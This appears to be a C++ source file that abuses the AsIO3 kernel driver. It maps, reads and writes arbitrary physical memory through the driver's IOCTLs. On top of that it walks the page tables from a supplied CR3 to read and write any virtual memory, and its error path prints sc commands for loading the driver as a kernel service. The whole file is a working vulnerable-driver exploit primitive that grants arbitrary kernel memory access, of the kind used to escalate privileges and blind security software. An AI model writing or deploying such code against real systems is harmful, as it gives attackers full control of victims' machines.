
#include "asio_driver.h"
#include <vector>

AsIODriver::AsIODriver() : hDriver(INVALID_HANDLE_VALUE) {}

AsIODriver::~AsIODriver() {
    
    for (auto& region : mappedRegions) {
        UnmapPhysicalMemory(region.virtualAddress);
    }
    
    if (hDriver != INVALID_HANDLE_VALUE) {
        CloseHandle(hDriver);
    }
}

bool AsIODriver::Initialize() {
    hDriver = CreateFileA(
        ASIO_DEVICE_NAME,
        GENERIC_READ | GENERIC_WRITE,
        0, nullptr, OPEN_EXISTING, 0, nullptr
    );
    
    if (hDriver == INVALID_HANDLE_VALUE) {
        DWORD error = GetLastError();
        std::cerr << "[!] Failed to open AsIO3 driver: " << error << std::endl;
        
        if (error == 2) { 
            std::cerr << "[!] Driver not loaded. Run:" << std::endl;
            std::cerr << "    sc create AsIO3 type= kernel binPath= \"path\\to\\AsIO3.sys\"" << std::endl;
            std::cerr << "    sc start AsIO3" << std::endl;
        }
        
        return false;
    }
    
    std::cout << "[+] AsIO3 driver opened successfully" << std::endl;
    return true;
}

bool AsIODriver::MapPhysicalMemory(ULONGLONG physicalAddress, ULONG size, PVOID& virtualAddress) {
    ASIO_PHYSICAL_MEMORY_INFO info = {0};
    info.InterfaceType = 0;
    info.Bus = 0;
    info.Address = physicalAddress;
    info.Length = size;
    info.VirtualAddress = nullptr;
    
    DWORD bytesReturned = 0;
    BOOL result = DeviceIoControl(
        hDriver,
        IOCTL_ASIO_MAP_USER_PHYSICAL_MEMORY,
        &info,
        sizeof(info),
        &info,
        sizeof(info),
        &bytesReturned,
        nullptr
    );
    
    if (!result || info.VirtualAddress == nullptr) {
        std::cerr << "[!] Failed to map physical address 0x" << std::hex << physicalAddress 
                  << ": " << std::dec << GetLastError() << std::endl;
        return false;
    }
    
    virtualAddress = info.VirtualAddress;
    
    
    MappedRegion region;
    region.physicalAddress = physicalAddress;
    region.virtualAddress = virtualAddress;
    region.size = size;
    mappedRegions.push_back(region);
    
    std::cout << "[+] Mapped physical 0x" << std::hex << physicalAddress 
              << " -> virtual " << virtualAddress << std::dec << std::endl;
    
    return true;
}

bool AsIODriver::UnmapPhysicalMemory(PVOID virtualAddress) {
    ASIO_PHYSICAL_MEMORY_INFO info = {0};
    info.VirtualAddress = virtualAddress;
    
    DWORD bytesReturned = 0;
    BOOL result = DeviceIoControl(
        hDriver,
        IOCTL_ASIO_UNMAP_USER_PHYSICAL_MEMORY,
        &info,
        sizeof(info),
        nullptr,
        0,
        &bytesReturned,
        nullptr
    );
    
    if (!result) {
        return false;
    }
    
    
    mappedRegions.erase(
        std::remove_if(mappedRegions.begin(), mappedRegions.end(),
            [virtualAddress](const MappedRegion& r) { return r.virtualAddress == virtualAddress; }),
        mappedRegions.end()
    );
    
    return true;
}

bool AsIODriver::ReadPhysicalMemory(ULONGLONG physicalAddress, PVOID buffer, SIZE_T size) {
    PVOID mappedAddress = nullptr;
    
    if (!MapPhysicalMemory(physicalAddress, (ULONG)size, mappedAddress)) {
        return false;
    }
    
    __try {
        memcpy(buffer, mappedAddress, size);
    }
    __except (EXCEPTION_EXECUTE_HANDLER) {
        UnmapPhysicalMemory(mappedAddress);
        return false;
    }
    
    UnmapPhysicalMemory(mappedAddress);
    return true;
}

bool AsIODriver::WritePhysicalMemory(ULONGLONG physicalAddress, PVOID buffer, SIZE_T size) {
    PVOID mappedAddress = nullptr;
    
    if (!MapPhysicalMemory(physicalAddress, (ULONG)size, mappedAddress)) {
        return false;
    }
    
    __try {
        memcpy(mappedAddress, buffer, size);
    }
    __except (EXCEPTION_EXECUTE_HANDLER) {
        UnmapPhysicalMemory(mappedAddress);
        return false;
    }
    
    UnmapPhysicalMemory(mappedAddress);
    return true;
}





VirtualMemory::VirtualMemory(AsIODriver* driver, ULONG64 cr3) 
    : asio(driver), dirBase(cr3) {}

ULONG64 VirtualMemory::TranslateAddress(ULONG64 virtualAddress) {
    
    
    
    ULONG64 pml4Index = (virtualAddress >> 39) & 0x1FF;
    ULONG64 pdptIndex = (virtualAddress >> 30) & 0x1FF;
    ULONG64 pdIndex = (virtualAddress >> 21) & 0x1FF;
    ULONG64 ptIndex = (virtualAddress >> 12) & 0x1FF;
    ULONG64 offset = virtualAddress & 0xFFF;
    
    
    ULONG64 pml4Address = (dirBase & ~0xFFF) + pml4Index * 8;
    ULONG64 pml4Entry = 0;
    if (!asio->ReadPhysicalMemory(pml4Address, &pml4Entry, sizeof(pml4Entry))) {
        return 0;
    }
    
    if (!(pml4Entry & 1)) { 
        return 0;
    }
    
    
    ULONG64 pdptAddress = (pml4Entry & 0x000FFFFFFFFFF000) + pdptIndex * 8;
    ULONG64 pdptEntry = 0;
    if (!asio->ReadPhysicalMemory(pdptAddress, &pdptEntry, sizeof(pdptEntry))) {
        return 0;
    }
    
    if (!(pdptEntry & 1)) {
        return 0;
    }
    
    
    if (pdptEntry & 0x80) {
        return (pdptEntry & 0x000FFFFFC0000000) + (virtualAddress & 0x3FFFFFFF);
    }
    
    
    ULONG64 pdAddress = (pdptEntry & 0x000FFFFFFFFFF000) + pdIndex * 8;
    ULONG64 pdEntry = 0;
    if (!asio->ReadPhysicalMemory(pdAddress, &pdEntry, sizeof(pdEntry))) {
        return 0;
    }
    
    if (!(pdEntry & 1)) {
        return 0;
    }
    
    
    if (pdEntry & 0x80) {
        return (pdEntry & 0x000FFFFFFFE00000) + (virtualAddress & 0x1FFFFF);
    }
    
    
    ULONG64 ptAddress = (pdEntry & 0x000FFFFFFFFFF000) + ptIndex * 8;
    ULONG64 ptEntry = 0;
    if (!asio->ReadPhysicalMemory(ptAddress, &ptEntry, sizeof(ptEntry))) {
        return 0;
    }
    
    if (!(ptEntry & 1)) {
        return 0;
    }
    
    
    ULONG64 physicalPage = ptEntry & 0x000FFFFFFFFFF000;
    return physicalPage + offset;
}

bool VirtualMemory::ReadVirtual(ULONG64 virtualAddress, PVOID buffer, SIZE_T size) {
    SIZE_T bytesRead = 0;
    PUCHAR bufferPtr = (PUCHAR)buffer;
    
    while (bytesRead < size) {
        ULONG64 currentVA = virtualAddress + bytesRead;
        ULONG64 pageOffset = currentVA & 0xFFF;
        SIZE_T bytesToRead = min(size - bytesRead, 0x1000 - pageOffset);
        
        ULONG64 physicalAddress = TranslateAddress(currentVA);
        if (physicalAddress == 0) {
            std::cerr << "[!] Failed to translate VA 0x" << std::hex << currentVA << std::dec << std::endl;
            return false;
        }
        
        if (!asio->ReadPhysicalMemory(physicalAddress, bufferPtr + bytesRead, bytesToRead)) {
            return false;
        }
        
        bytesRead += bytesToRead;
    }
    
    return true;
}

bool VirtualMemory::WriteVirtual(ULONG64 virtualAddress, PVOID buffer, SIZE_T size) {
    SIZE_T bytesWritten = 0;
    PUCHAR bufferPtr = (PUCHAR)buffer;
    
    while (bytesWritten < size) {
        ULONG64 currentVA = virtualAddress + bytesWritten;
        ULONG64 pageOffset = currentVA & 0xFFF;
        SIZE_T bytesToWrite = min(size - bytesWritten, 0x1000 - pageOffset);
        
        ULONG64 physicalAddress = TranslateAddress(currentVA);
        if (physicalAddress == 0) {
            return false;
        }
        
        if (!asio->WritePhysicalMemory(physicalAddress, bufferPtr + bytesWritten, bytesToWrite)) {
            return false;
        }
        
        bytesWritten += bytesToWrite;
    }
    
    return true;
}
